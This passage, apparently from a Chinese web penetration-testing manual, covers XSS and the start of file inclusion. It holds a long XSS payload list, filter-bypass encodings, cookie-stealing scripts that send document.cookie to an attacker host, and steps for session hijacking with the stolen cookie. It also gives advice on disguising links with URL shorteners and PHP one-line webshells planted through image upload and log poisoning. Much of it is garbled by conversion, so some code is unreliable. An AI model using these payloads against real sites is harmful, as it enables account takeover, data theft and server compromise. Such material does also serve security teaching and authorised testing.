(55)EMBED 标签,你可以嵌入 FLASH,其中包涵 XSS 

<EMBED SRC="http://3w.org/XSS/xss.swf" ></EMBED> 

(56)在 flash 中使用 ActionScrpt 可以混进你 XSS 的代码 

a="get"; ${ \mathrm { b } } = \prime \prime$ URL(\""; $\mathrm { c } \mathrm { = } ^ { \prime \prime }$ javascript:";d="alert('XSS');\")";eval_r(a+b+c+d); 

(57)XML namespace.HTC 文件必须和你的 XSS 载体在一台服务器上 

<HTML xmlns:xss><?import namespace $= ^ { \prime }$ "xss" 

implementation="http://3w.org/XSS/xss.htc"><xss:xss>XSS</xss:xss></HTML> 

(58)如果过滤了你的 JS你可以在图片里添加 JS代码来利用 

<SCRIPT SRC=""></SCRIPT> 

(59)IMG嵌入式命令,可执行任意命令 

<IMG SRC="http://www.a.com/a.php?a=b"> 

(60)IMG 嵌入式命令(a.jpg 在同服务器) 

Redirect 302 /a.jpg http://www.XXX.com/admin.asp&deleteuser 

(61)绕符号过滤 

<SCRIPT $\mathrm { a } { = } ^ { \prime \prime } { > } ^ { \prime \prime }$ SRC="http://3w.org/xss.js"></SCRIPT> 

(62)<SCRIPT $= ^ { \prime \prime } \rangle ^ { \prime \prime }$ SRC="http://3w.org/xss.js"></SCRIPT> 

(63)<SCRIPT a=">" " SRC="http://3w.org/xss.js"></SCRIPT> 

(64)<SCRIPT "a='>'" SRC="http://3w.org/xss.js"></SCRIPT> 

(65)<SCRIPT a=`>` SRC="http://3w.org/xss.js"></SCRIPT> 

(66)12-7-1 T00LS - Powered by Discuz! Board 

https://www.a.com/viewthread.php?action=printable&tid=15267 4/6<SCRIPT a=">'>" 

SRC="http://3w.org/xss.js"></SCRIPT> 

(67)<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="http://3w.org/xss.js"></SCRIPT> 

(68)URL 绕行 

<A HREF="http://127.0.0.1/">XSS</A> 

(69)URL 编码 

<A HREF="http://3w.org">XSS</A> 

(70)IP 十进制 

<A HREF="http://3232235521″>XSS</A> 

(71)IP 十六进制 

<A HREF $\mathop { \cdot } = \mathop { \prime }$ "http://0xc0.0xa8.0×00.0×01″>XSS</A> 

(72)IP 八进制 

<A HREF $\mathop { \cdot } = \mathop { \prime }$ "http://0300.0250.0000.0001″>XSS</A> 

(73)混合编码 

<A HREF $\mathop { \cdot } = \mathop { \prime }$ "http://6 6.000146.0×7.147/"">XSS</A> 

(74)节省[http:] 

<A HREF="//www.google.com/">XSS</A> 

(75)节省[www] 

<A HREF="http://google.com/">XSS</A> 

(76)绝对点绝对 DNS 

<A HREF="http://www.google.com./">XSS</A> 

(77)javascript 链接 

<A HREF="javascript:document.location='http://www.google.com/'">XSS</A> 

# 3.7. xss 常见利用

xss漏洞能够通过构造恶意的 xss语句实现很多功能，其中最常用的时，构造 xss恶意代码获取对方浏览 器的 cookie。 

保存为 js 

var img=document.createElement("img"); 

img.sr $: = ^ { \prime \prime }$ http://www.evil.com/log?"+escape(document.cookie); 

document.body.appendChild(img); 

<script src $= ^ { \prime }$ "http://192.168.0.127/xss.js"></script> 

当发现存在 xss漏洞时，如果只是弹出信息窗口，这样只能证明存在一个 xss漏洞，想再进一步深入的话， 就必须学会加载 xss攻击 payload。同时加载 payload也要考虑到语句的长度，语句是越短越好，因为有 的插入语句的长度会被限制。 

常见的加载攻击语句有<script src="http://192.168.0.121/xss.js"></script> 单引号可以去掉 

<script src=http://192.168.0.121/xss.js></script>可以变成<script 

src=//192.168.0.121/xss.js></script> 这种格式如果网站是 http 会自动加载 http，如果网站是 https 会自动变成 https。 

在 kali 里面打开 sudo python -m SimpleHTTPServer 80 小型 web 服务 

登陆 dvwa 后台输入 xss代码，插入之后，受害者访问该网页就会把它的 cookie发送到kali的 web服务 上。查看日志就能得到 cookie 

# 3.8. 加载远程攻击的 paylod

# 常见的标准 payload

注意 网站采用的协议。 

```html
<script src="http://192.168.0.121/xss.js"></script>  
<script src="https://192.168.0.121/xss.js"></script>  
自动选择协议  
<script src="/192.168.0.121/xss.js"></script> 
```

# 图片创建加载连接

```txt
<img src=''>  
onerror=document.body.appendChild(document.createElement('script')).src='/192.168.0.110/xss.js'> 
```

# 字符并接

这种一般是输入的字符有限制的时候使用 

```html
<script>z='document.'</script>  
<script>z=z+'write.'"</script>  
<script>z=z+'<script></script>  
<script>z=z+' src=ht'<script>  
<script>z=z+' tp://www.'</script>  
<script>z=z+' xsstools'<script>  
<script>z=z+.com/a'<script>  
<script>z=z+' mER'<sc'<script>  
<script>z=z+' ript'}</script>  
<script>eval(z)</script> 
```

有的情况要用/**/注释不需要的代码。 

# jquery 加载

```html
<script>$.<script>(//www.xsstools.com/amER");</script> 
```

# 3.9. 搭建 xss漏洞利用平台

xss漏洞利用平台,集合了xss 攻击的多种方法，很方便快捷的利用xss 漏洞，生成攻击代码。 

使用 phpstudy新建网站和数据库 

![](image_渗透测试手册WEB安全漏洞/55051a2b84517c377b1f065ac38eda69095c8b81b4d15392edf1f362235c7087.jpg)


下载源码 https://github.com/78778443/xssplatform 解压当前目录 填写信息即可安装。 

![](image_渗透测试手册WEB安全漏洞/b36a0e93ee0a96bd1467f3f8f17602362ecad836cbdbed518eafcdd5e0299aa4.jpg)


数据库地址： 

127.0.0.1 

数据库用户名： 

www_xss123_com 

数据库密码： 

数据库名称： 

www_xss123_com 

管理员： 

admin 

管理员密码： 


设置为伪静态


![](image_渗透测试手册WEB安全漏洞/8cc2798a7291252fbe0114c451e96a6dfc27a1af465bc02a09421bb8f703574a.jpg)



测试伪静态


![](image_渗透测试手册WEB安全漏洞/4bb1a21012349eadb72aac0b014e76329dfd14821106ce57f8fee9c9f7a6d993.jpg)


创建攻击模块 选择 keepsession 如果攻击成功后，cookie一直会请求刷新。 

![](image_渗透测试手册WEB安全漏洞/178cd5bb35789ddeadcc4ebd717972d48969a5508e05ea55dd9277ac304f6138.jpg)


# 3.10. 利用 xss 平台盗取 cookie 登录

将恶意代码插入存在漏洞的页面，当用户访问有问题的网页时，浏览器会加载恶意的攻击代码，会获取当 前受害者访问网站的 cookie发送到攻击者的服务器里。 

在留言处插入 xss 恶意</textarea>'"><script 

src=http://www.xss123.com/eciAKj?1623635663></script> 

用户访问带有恶意代码的网页 发送用户的访问该网页的 cookie 

![](image_渗透测试手册WEB安全漏洞/14a57b6014bb3742a7a08420746a0b8a17ea7ee8d175bd50a82287654f6e7561.jpg)


xss利用平台获取的 cookie 如果获取的 cookie是后台管理员登录的认证 cookie， 

![](image_渗透测试手册WEB安全漏洞/9223b243d7bc7e05050c4c732c8c7b4e240d331b985bbb7adc084bb8c6142e5e.jpg)


替换 cookie即可登录后台。 

以 dvwa 存储型 xss漏洞为例，输入恶意代码， 

![](image_渗透测试手册WEB安全漏洞/6bd5a803078c6f142c9bbba1c6e922690ef933f9e693b55da980b4e5655b77e1.jpg)


用户登录后，访问带有恶意代码的网页，盗取 cookie发送到攻击者服务端。攻击者盗取 cookie后 访问该 页面，修改 cookie即可登录有验证的后台。 

![](image_渗透测试手册WEB安全漏洞/bc0fd412235997b06c1a74d0659ebe879f215cc89e67d123e827815ddd6c21c3.jpg)


![](image_渗透测试手册WEB安全漏洞/402777c7b625a3979498ec6513985fb7e95374d91ba81da6664341bbb731bb40.jpg)


# 3.11. xss 编码绕过

# 3.11.1. gpc 过滤字符

如果 gpc开启的时候，特殊字符会被加上斜杠即，'变成\' xss 攻击代码不要带用单引号或双引号。 绕过 gpc 在php 高 版本 gpc默认是没有的，但是开发程序员会使用 addcslashes()对特殊字符进行转义。 <script src='http://www.xss123.com/JGdbsl?1623638390'></script>这个是执行不了的 <script src=http://www.xss123.com/JGdbsl?1623638390></script> 没有单引号可执行。 

# 3.11.2. 过滤 alert

当页面过滤 alert这个函数时，因为这个函数会弹窗，不仅很多程序会对他进行过滤，而且很多 waf都会 对其进行拦截。所以不存在 alert即可 

<script>prompt(/xss/);</script>   
<script>confirm(1);</script>   
<script src $\equiv$ http://www.xss123.com/eciAKj?1623635663></script> 

# 3.11.3. 过滤标签

在程序里如果使用 html 实体过滤 在 php 会使用 htmlspecialchars()对输入的字符进行实体化 实体化之 后的字符不会在 html 执行。把预定义的字符 "<" （小于）和 ">" （大于）转换为 HTML 实体，构造 xss 恶意代码大多数都必须使用<或者>，这两个字符被实体化后在 html里就不能执行了。 

预定义的字符是： 

& (和号)成为 &amp 

" (双引号)成为 &quot 

(单引号)成为&#039 

< (小于)成为 &lt 

>(大于)成为 &gt 

```html
<head></head>
< body >&lt;/script&gt;alert(1);</body> 
```

但是有在 input 这些标签里是不用考虑标签实体化，因为用不上<>这两个标签。 

```javascript
<input type="text" name="username" value=""/> onclick="javascript:alert('xsx');"; 
```

$\leftarrow \rightarrow$ 127.0.0.1:8020/moon/a.html?_hbt=1623687344189 127.0.0.1:8020 显示 xss 确定 

# 3.11.4. ascii 编码

```html
<script>alert(String.fromCharCode(88,83,83))</script> 
```

# 3.11.5. url 编码

```html
<a href="javascript:%61%6c%65%72%74%28%32%29">123</a> 
```

# 3.11.6. JS 编码

```txt
https://www.jb51.net/tools/zhuanhuan.htm 
```

八进制编码 

```html
<script>eval("\141\154\145\162\164\50\61\51");</script> 
```

16进制编码 

```html
<script>eval("\x61\x6c\x65\x72\x74\x28\x31\x29")</script> 
```

jsunicode 编码 

```html
<script>\u0061\u006c\u0065\u0072\u0074'(xsx)");</script> 
```

# 3.11.7. HTML 编码

在 $\mathop { \left. \frac { \ d S } { \ d e ^ { - } } \right. } =$ 后可以解析 html编码 

十进制 

```txt
<img src="x" onerror="/#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;" /> 
```

```txt
<button onclick="confirm('7&#39;);" Button</button> 
```

十六进制 

```txt
<img src="x" onerror="/&#x61;&#x6C;&#x65;&#x72;&#x74;&#x31;&#x29;" /> 
```

# 3.11.8. base64 编码

使用伪协议 base64 解码执行 xss 

<a href="data:text/html;base64,PHNJcmlwdD5hbGVydCgxKTwvc2NyaXBOPg $=$ >111</a> 

<object data="data:text/html;base64,PHNjcm1wdD5hbGVydCgxKTwvc2NyaXBOPg $=$ >></object> 

```html
<iframe src="data:text/html;base64, PHNjcmlwdD5hbGVydCgxTwvc2NyaXBOPg=}"></iframe> 
```

# 3.12. xss 实战

通过上面，学习了 xss 的原理和基础知识，在渗透测试中，xss 是广泛的存在的，发现挖掘这种漏洞相对 比较容易，管理员也不会过多地关注这种漏洞。 

# 3.13. 反射型 xss 挖掘

1.寻找用户能够输入，在客户端可控的输入点。 

2.输入恶意参数后，能够原型输出，输入没有过滤恶意代码。 

# 3.14. 反射型 xss 挖掘与利用

输入检测代码浏览器查看网页源码是否过滤，如果过滤了，过滤一般是实体过滤，如图 

1 

<table><tr><td>显示结果</td><td>描述</td><td>实体名称</td><td>实体编号</td></tr><tr><td></td><td>空格</td><td>&amp;nbsp;</td><td>&amp;#160;</td></tr><tr><td>&lt;</td><td>小于号</td><td>&lt;;</td><td>&amp;#60;</td></tr><tr><td>&gt;</td><td>大于号</td><td>&gt;;</td><td>&amp;#62;</td></tr><tr><td>&amp;</td><td>和号</td><td>&amp;;</td><td>&amp;#38;</td></tr><tr><td>&quot;</td><td>引号</td><td>&quot;</td><td>&amp;#34;</td></tr><tr><td>&#x27;</td><td>撇号</td><td>&#x27;</td><td>&amp;#39;</td></tr><tr><td>\(\Phi\)</td><td>分 (cent)</td><td>\(\&amp; \text{cent}\);</td><td>&amp;#162;</td></tr><tr><td>£</td><td>镑 (pound)</td><td>\(\&amp; \text{pound}\);</td><td>&amp;#163;</td></tr><tr><td>¥</td><td>元 (yen)</td><td>\(&amp;yen\);</td><td>&amp;#165;</td></tr><tr><td>€</td><td>欧元 (euro)</td><td>\(\&amp; \text{euro}\);</td><td>&amp;#8364;</td></tr><tr><td>§</td><td>小节</td><td>\(\&amp; \text{sect}\);</td><td>&amp;#167;</td></tr><tr><td>©</td><td>版权 (copyright)</td><td>\(\&amp; \text{copy}\);</td><td>&amp;#169;</td></tr><tr><td>®</td><td>注册商标</td><td>\(\&amp; \text{reg}\);</td><td>&amp;#174;</td></tr><tr><td>TM</td><td>商标</td><td>\(\&amp; \text{trade}\);</td><td>&amp;#8482;</td></tr><tr><td>×</td><td>乘号</td><td>\(\&amp; \text{times}\);</td><td>&amp;#215;</td></tr><tr><td>÷</td><td>除号</td><td>\(\&amp; \text{divide}\);</td><td>&amp;#247;</td></tr></table>

<>实体变成 &lt; &gt;在 html里是不能执行的。所以就不会产生 xss漏洞 

![](image_渗透测试手册WEB安全漏洞/0bdbb17c08ecf96b3d1cf05a1496a458a847f69136f57b9465ae502dc76c3697.jpg)


输入测试语句后，发现标签没有过滤，数据没有插入数据库的，这种属于反射型 xss漏洞。 

# 3.15. 反射型xss漏洞源码分析

```txt
$GET['message'] =
ShtmL.="cp class='notice'">愿你和{$_GET['message']}一样,永远年轻,永远热血沸腾! </p><img src={'SPIKA_RO}
) assets/images/nbplayer/kobe.png '/};
} else {
$shtmL.="<p class='notice'>who is {{_GET['message']} ,i don't care! </p>";
}
} 
```

$_GET['mseeage'] 从客户端获取值，再用 echo 直接输出字符串，没有任何过滤， 

# 3.16. 反射型 xss 攻击

在 xss利用里生成攻击模块后，获取代码与当前漏洞页面结合使用， 

http://192.168.0.115/06/vul/xss/xss_reflected_get.php?message=%3Cscript%20src=http://www.xss 

123.com/Pc1Ugp?1623757975%3E%3C/script%3E&submit=submit 

将构造好的代码发送给管理员，或者攻击目标，如果受害者，访问这个拦截，就会获取用户访问这个网站 的 cookie，如果是登录的 cookie，则攻击者把 cookie替换受害者浏览器的 cookie，即可获取用户登录这 个这个网站的登录权限。 

为了更加隐蔽的隐藏攻击代码，可以把当前的代码进行缩短。例如把 url放入短网址平台，生成一个比较 短的 url，发送给目标。 

![](image_渗透测试手册WEB安全漏洞/f5028dd4061ca24d766d9e55591494e64f7add70671c03a1310c4c3dcc5e1758.jpg)


# 3.17. 存储型 xss 漏洞挖掘

寻找一切能输入的地方，例如留言板、发表文章、友情链接，能与数据库交互的地方，都有可能存在 xss 漏洞，除了检测输入还要检测输出是否有过滤。 

# 3.18. 存储型 xss 漏洞分析

从客户端里获取留言记录，没有任何过滤，拼接到 SQL语句里，再插入到数据库中，当有人访问这个页面 时，因为$html是直接输出的，没有任何过滤，所以能直接加载恶意代码。 

```perl
include_once $PIKA_ROOT_DIR."inc/config.inc.php";
include_once $PIKA_ROOT_DIR."inc/mysql.inc.php";
$link=connect();
$lxml='';
if(array_key_exists("message", $_POST) && $_POST['message']!=null){
$message=escape($link, $_POST['message']);
$query="insert into message(content,time) values('$message',now())";
$result=execute($link, $query);
if(mYSQL_aftected_rows($link)=1){
$lxml.="<p>数据库出现异常，提交失败! </p>";
}
} 
```

```php
<div class="main-content">
    <div class="main-content-inner">
        <div class="breadcrumbs ace save-state" id="breadcrumbs">
            <ul class="breadcrumb">
                <li>
                    <i class="ace-Icon fa fa-home home-Icon"></i>
                    <a href="xss.php">xss</a>
                </li>
            <li class="active">存储型xss</li>
        </ul></i--/.breadcrumb -->
    </href="#" style="float:right" data-container="body" data-toggle="popover" data-placement="bottom" title>
    data-content="无用提示：这个留言板的框框是可以拉长和拉宽的，还行不，大兄弟！”>
    点一下提示~
</div>
<div class="page-content">
    <div class="xss_main">
        <p class="xss title">我是一个留言板:</p>
    </form method="post">
        <textarea class="xss_in" name="message"></textarea><br />
    <input class="xss_submit" type="submit" name="submit" value="submit" />
</form>
<div id="show_message">
    <br />
    <br />
    <p class="line">留言列表:</p>
    <?php echo $html;
    $query="select * from message";
    $result=execute($link, $query);
    while ($data=mysqlclient_fetchAssoc($result)){ 
        echo "<p class='con'>{$data['content']} </p> </a href='xss_stored.php?id=$data['id']} </p>
    } 
    echo $html; 
```

# 3.19. 存储型 xss 攻击

在留言板输入 xss利用平台的恶意代码，有人访问这个页面就会盗取它的 cookie 

![](image_渗透测试手册WEB安全漏洞/2bce5f1565e70c2b7f6b1344e04cb5c35126024bf1492e1816e126a39d2c753c.jpg)


![](image_渗透测试手册WEB安全漏洞/825ee5f755ce8b92ce49152181c3b4bee057435927aa6bdde5a3884007a9e2b7.jpg)


# 3.20. dom 型 xss 漏洞挖掘

dom型 xss是用过改变 html的属性或动作造成的xss 型漏洞。 

查找能操作 html 属性的函数，特别是 document.getElementById、document.getElementsByName、 

document.getElementsByTagName 

getElementById() 返回对拥有指定 id 的第一个对象的引用。 

getElementsByName() 返回带有指定名称的对象集合。 

getElementsByTagName() 返回带有指定标签名的对象集合。 

getelementbyid.innerHTML 更改 html 的字符串 

和 js输出的函数 

document.write(); 

# 3.21. dom 型 xss 漏洞代码

点击 button 会自动加载 domxss()函数，这个函数通过 document.getElementById("text")获取文本的值， 再将这个值拼接字符串后改变 dom 的html。 

```html
</div>  
<div class="page-content">  
<div id="xssd_main">  
<script>  
function domxss() {  
var str = document.getElementById("text").value;  
document.getElementById("dom").innerHTML = "<a href='''+str+''>what do you see? </a>";  
}  
//试试：'><img src="#" onmouseover="alert('xss')">  
//试试：' onclick="alert('xss')", 闭合掉就行  
</script>  
<!--a href="''" onclick=('xss')-->  
<input id="text" name="text" type="text" value=""/>  
<input id="button" type="button" value="click me!" onclick="domxss()"/>  
<div id="dom"></div>  
</div> 
```

# 3.22. dom 型 xss 攻击

dom xss因为是从客户端输入输出的，利用相比其他 xss漏洞相对来说难一些。 

首先用启动打开卡里启动简单的 web服务器 

```txt
sudo python -m SimpleHTTPServer 80 
```

输入点击连接 

javascript:eval(document.location="http://192.168.0.170/?cookie $=$ "document cookie));// 

![](image_渗透测试手册WEB安全漏洞/64491030c43b598d7d7ff809d8968bb02f2fcdb7bf748f44169f70a0bcf6330b.jpg)


# 3.23. xss 进阶实战

# 3.23.1. 例子 1 domxss 漏洞挖掘

打开 pikachu 靶场 dom 型 xss 分析源码 搜索 domxss 函数 

分析代码 

![](image_渗透测试手册WEB安全漏洞/e417570ae0420cbcc8f92ebf00339ca38acd8e6c35779fcf6b3ceb88746b181d.jpg)


document.getElementById $\mathrm { ( ^ { \prime \prime } d o m ^ { \prime \prime } ) }$ .innerHTML = "<a href='"+xss+"'>就让往事都随风,都随风吧</a>"; 拼接字符改变 dom 的 html 

发现是 a 标签 所以可以使用 javascript:alert(/xss/) 

![](image_渗透测试手册WEB安全漏洞/f5c192daf6950bbc5797aa8094f3ecd4894c057c61ba400a3f515b1068c2b27b.jpg)


# 3.23.2. 例子 2 xss 反射性漏洞

![](image_渗透测试手册WEB安全漏洞/f952f1d61758f8ae6553171b4d7f5fb39c22bdd8c593622c2d826c1da27c34ec.jpg)


过滤 message 的 script 但是没有区分大小写。所以输入<SCRIPT>alert(/xss/)</sCRIpt> 

![](image_渗透测试手册WEB安全漏洞/d8ebf300775ed1b8819b9987538b6fea4654d3299bad06ba550a15277d47b87a.jpg)


# 3.23.3. 例子 3 xss 反射性漏洞

输入测试语句发现发现连接文字是过滤的，但是 url部分没有过滤。 

![](image_渗透测试手册WEB安全漏洞/42b40fb45638307dfb7628a6b363ad37af9b6b18555d2567742de3d65cccaca5.jpg)


# 构造语句

http://192.168.0.103/06/vul/xss/xss_02.php?message=javascript:alert(/xss/)&submit=submit 

![](image_渗透测试手册WEB安全漏洞/28413c9be7fcf108638c37063c97cbe62cd3f7c62f19f1e31efb2ea9d97c1b7c.jpg)


# 3.23.4. 例子 3 dom 反射性漏洞

![](image_渗透测试手册WEB安全漏洞/20b5f8cba3abc3176e3b1275e3a352725849d02985f44224d6cc483a94515ee5.jpg)


输入<>查看源码 

```html
03</div></main-content>
04
05
06<script>
07 $ms='tmac'<';
08 if($ms.length != 0) {
09 if($ms=="tmac") {
10 $('#fromjs').text('tmac确实厉害,看那小眼神.')
11 }else {
12 // alert($ms);
13 $('#fromjs').text('无论如何不要放弃心中所爱.')
14 }
15
16 }
17
18
19 </script>
20 
```

输入的参数没有被过滤。构造语句即可弹 xss窗 

';alert('xss')// 单引号闭合前面 //注释后面字符 

![](image_渗透测试手册WEB安全漏洞/b8122f750758b5cbf2373c123b7ef60f53444909ea664d554015cc400faedb16.jpg)


# 3.24. xss 项目实战挖掘 cms xss 漏洞

Gnuboard是韩国Sir 公司开发一套PHP+Mysql 可扩展论坛程序。将主程序与Skin（风格文件）完全剥离， 通过 skin的编辑可以制作人才就业网站、房产信息平台、供求信息发布、甚至可以作为企业产品展示。 

![](image_渗透测试手册WEB安全漏洞/95e310e6bdd86d8db4de80b0ddcdf070fcfb148afcc70d89ca5a150b2fd57b5a.jpg)


挖掘 xss漏洞 寻找可控参数，输入标签，右键查看源码，是否有队输入的内容过滤。如果存在标签过滤， 则尝试绕过过滤，没有过滤的情况下，构造而已代码即可。 

# 3.24.1. 反射型 xss 漏洞一

检测方法在网址？输入标签查看源码 

![](image_渗透测试手册WEB安全漏洞/091a5d8b45c7ad646b261dc4dbb6e72d7126b22162fef978db708a5c58abb3d5.jpg)


查看源码 搜索 moonsec发现标签没有过滤，构造恶意代码。闭合代码双引 

号 $? ^ { \prime \prime } > \cdot$ <script>alert('xss')</script> 

![](image_渗透测试手册WEB安全漏洞/60f96f7fbc447d236f13bc3baec2db711789cee9596963e1f390fb2d0f5c8151.jpg)


http://www.xss01.com/index.php?moonsec%22%3E%3Cscript%3Ealert(%27xss%27)%3C/script%3E 

# 3.24.2. 反射型 xss 漏洞二

在登录用户处，尝试登录抓包仔细查看返回内容。查看是否有相同点 

![](image_渗透测试手册WEB安全漏洞/b2177e12282be9d56eb4852c5af96384644f36b88d41556bfb942249245bddae.jpg)


document.location.replace 这个 js 的意思 载入新文档替换当前页面。 

同样可以用双引号闭合语句执行恶意语句。 

http://www.xss01.com/bbs/login.php");alert('xss');// 

```txt
POST / DSS/login_check.pnp HTTP/1.1
2 Host: www.test34.com
3 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0)
4 Accept:
    text/html, application/xhtml+xml, application/xml;q=0.9, image/webp, */;
    q=0.8
5 Accept-Language:
        zh-CN, zh;q=0.8, zh-TW;q=0.7, zh-HK;q=0.5, en-US;q=0.3, en;q=0.2
6 Accept-Encoding: gzip, deflate
7 Content-Type: application/x-www-form-xml
8 Content-Length: 61
9 Origin: http://www.test34.com
0 Connection: close
1 Referer:http://www.test34.com/bbs/login.php);alert('xss');
2 Cookie: PHPSESSID=camsjrbcbpfeis888g7128857;
3 CaD363701f23f8a75028924a3af643=MT13LjAuMC4x;
4 ck.Font Resize_rmv_class=; ck.Font Resize_add_class=
5 Upgrade-Insecure-Requests: 1
6 url=http://3A2F2Fwww.test34.com&mb_id=admin&mb_password=admin 
```

![](image_渗透测试手册WEB安全漏洞/d9b65289c26ef3873183b5d9fe2bf60120aac15a3132ddc03f06034632b177a4.jpg)


# 4. 文件包含漏洞

# 4.1. 文件包含漏洞描述

程序在引用文件的时，引用的文件名，用户可控的情况，传入的文件名没有经过合理的校验或校验不 严，从而操作了预想之外的文件，就有可能导致文件泄漏和恶意的代码注入。 

程序开发人员一般会把重复使用的函数写到单个文件中，需要使用某个函数时直接调用此文件，而无 需再次编写，这重文件调用的过程一般被称为文件包含。 

程序开发人员一般希望代码更灵活，所以将被包含的文件设置为变量，用来进行动态调用，但正是由于这 种灵活性，从而导致客户端可以调用一个恶意文件，造成文件包含漏洞。 

几乎所有脚本语言都会提供文件包含的功能，但文件包含漏洞在 PHP Web Application中居多, 

而在 JSP、ASP、ASP.NET 程序中却非常少，甚至没有，这是有些语言设计的弊端。在PHP 中经常出现包含 漏洞，但这并不意味这其他语言不存在。 

# 4.2. 常见文件包含函数

include()：执行到 include时才包含文件，找不到被包含文件时只会产生警告，脚本将继续执行 

require()：只要程序一运行就包含文件，找不到被包含的文件时会产生致命错误，并停止脚本 

include_once()和 require_once()：若文件中代码已被包含则不会再次包含 

# 4.3. 文件包含漏洞代码分析

![](image_渗透测试手册WEB安全漏洞/2aea4528359747358fa492666d6166614b1583134c21152ef617f8f69bba5d59.jpg)


$_GET['filename'] 接收客户端传的参数，其中没有任何过滤 带入到 include 函数中，include 包含这个 文件，引入到当前文件中，因此会造成文件包含漏洞。 

# 4.4. 文件包含漏洞的利用方法

文件包含漏洞，需要引入上传的文件到网站目录，或是服务器内部的文件，而且是权限是可读，才能引入 进来，或远程包含进来，但是需要条件。 

# 4.5. 本地包含文件

本地包含文件，被包含的文件在本地。 

# 4.5.1. 文件包含/etc/passwd

![](image_渗透测试手册WEB安全漏洞/707ba07084ce3f7950ed0bce164cd6694e5929c2f1c70647a7e6b2f7c68e2d96.jpg)


../是上一级路径。如果存在漏洞，文件又存在的时候，不是php 文件会被读取显示在页面中。/etc/passwd 文件是 linux里的敏感信息，文件里存有 linux用户的配置信息。 

# 4.5.2. 文件包含图片

寻找网站上传点，把 php恶意代码文件改成 jpg 上传到网站上，本地包含引入恶意代码，当文件被引入后 代码就被执行。 

<?php phpinfo();eval($_POST['cmd']);?> 保存为 shell.jpg 

上传图片格式到网站 再用文件包含漏洞引入图片 成功执行代码 

![](image_渗透测试手册WEB安全漏洞/042ec40a56562cad5887cf612366f0a401e7a6b9761b86b9614ec73c95509d42.jpg)


![](image_渗透测试手册WEB安全漏洞/bbeeac609c02c3bfe33863e87d167743fd70b4f6a829ffee9d86bd9efd671990.jpg)


# 4.5.3. 包含日志文件 getshell

中间件例如 iis 、apache、nginx 这些web 中间件，都会记录访问日志，如果访问日志中或错误日志中， 存在有 php代码，也可以引入到文件包含中。如果日志有 php恶意代码，也可导致 getshell。 

使用 burpsuite 访问 GET 填写 <?php phpinfo();eval($_POST[cmd]);?> 

![](image_渗透测试手册WEB安全漏洞/918e2ebe49b7d340807cebb47fb6f482a3523bc6d919200c040ef929ebb4371f.jpg)


在linux下日志文件权限默认是root 而php的权限是www-data 一般情况下都是读取不了，如果是windows 环境下是可以权限是允许的。 

linux 默认的 apache 日志文件路径是 

访问日志 

/var/log/apache2/access.log 

错误日志 

/var/log/apache2/error.log 

把文件日志包含进来即可 

# 4.5.4. 包含环境变量 getshell

修改 User-Agen 填写 php 代码 

```txt
2 Host: 192.168.0.103  
3 User-Agent: <?php phpinfo():?]  
4 Accept: text/html, application/xhtml+xml, application/xml; q=0.9, image/webp, */*; q=0.8  
5 Accept-Language: zh-CN, zh;q=0.8, zh-TW; q=0.7, zh-HK; q=0.5, en-US; q=0.3, en;q=0.2  
6 Accept-Encoding: gzip, deflate  
7 Connection: close  
8 Cookie: PHPSESSIONID=dg@n2d26jmb3hp6ghkaj2bao7  
9 Upgrade-Insecure-Requests: 1  
10 Cache-Control: max-age=0  
11  
12 
```

/proc/self/environ 这个文件里保存了系统的一些变量 

```txt
moonsec@moonsec:/var/www/html/06/vul/fileincludeS moonsec@moonsec:/var/www/html/06/vul/fileincludeSc cat /proc/self/environ XDG_VTNR-7XDG SESSION_ID=c2CLUTTER_IMModule=xinGDGREETER_DATA_DIR=/var/lib/lighttdm/data/moonsecSESSION=ubuntu NTINFO=/home/moonsec/gnupg/S,gpp-agent:0:TERM=xterm:256colorSHELL=/bin/bashXDG_MENU_PREFIX=gnome-VTE_VERSION=Linux_ACCESSIBILITY_ALWAYS_ON-1WINDDONID=56623114UPSTART_SESSION=unix:abstract:/com/ubuntu/unipstart-session/1000/10 E_KEYURING_CONTROL=GTK MODULES-gall:atk-bridge:unity-gtk-moduleUSER=moonsecLS COLORS=rs=0:dl=01:34;ln=01:36;hn=00:33;sn=01:35;do=01:35;bd=40:33;01;cd=40:33;01;ml=00:su=37:41;sg=30:43;ca=30:41;tw=30:42;ow=34:42;st=3-01:32;tar=01:31:*tqz=01:31:*arc=01:31:*ar=01:31:*tz=01:31:*lha=01:31:*lz#=01:31:*lzh=01:31:*lzma=01: 1z=01:31:tzx=01:31:tzo=01:31:tzt=01:31:tzip=01:31:tz=01:31:tz=01:31:tdz=01:31:tgz=01:31:tlrz=01:31:tjw=01:31:tjw=01:31:tzz=01:31:tzbz=01:31:tbbz=01:31:tz=01:31:tdeb=01:31:tvdp=01:31:tjv=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw=01:31:tjw==01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi=01:35*tgpi= 
```

如果权限足够，包含这个文件就能 getshell 

# 4.5.5. phpinfo 文件包含临时文件

原理: 利用 php post上传文件产生临时文件，phpinfo()读临时文件的路径和名字，本地包含漏洞生成 1 句话后门 

1.php在解析 multipart/form-data请求时，会创建临时文件，并写入上传内容，脚本执行后即删除 

2.phpinfo 可以输出$_FILE 信息 

3.通过多种方式争取时间，在临时文件删除前进行执行包含 

1）通过在数据报文中加入大量的垃圾数据，似 phpinfo 页面过大，导致 phpinfo 页面过大，导致 php输出 进入流式输出，并不一次输出完毕 

2）通过大量请求来延迟 php脚本的执行速度 

php post方式上传任意文件，服务器都会创建临时文件来保存文件内容。 

在 HTTP协议中为了方便进行文件传输，规定了一种基于表单的 HTML文件传输方法 

其中要确保上传表单的属性是 enctype $u ^ { - \prime \prime }$ multipart/form-data" 

其中 PHP 引擎对 enctype="multipart/form-data"这种请求的处理过程如下： 

1、请求到达； 

2、创建临时文件，并写入上传文件的内容； 

3、调用相应 PHP脚本进行处理，如校验名称、大小等； 

4、删除临时文件。 

PHP引擎会首先将文件内容保存到临时文件，然后进行相应的操作。临时文件的名称是 php+随机字符 。 

$_FILES 信息，包括临时文件路径、名称 

在 PHP中，有超全局变量$_FILES,保存上传文件的信息，包括文件名、类型、临时文件名、错误代号、大 小 

把文件上传到 phpinfo获取临时文件路径 

<!DOCTYPE html>   
<html>   
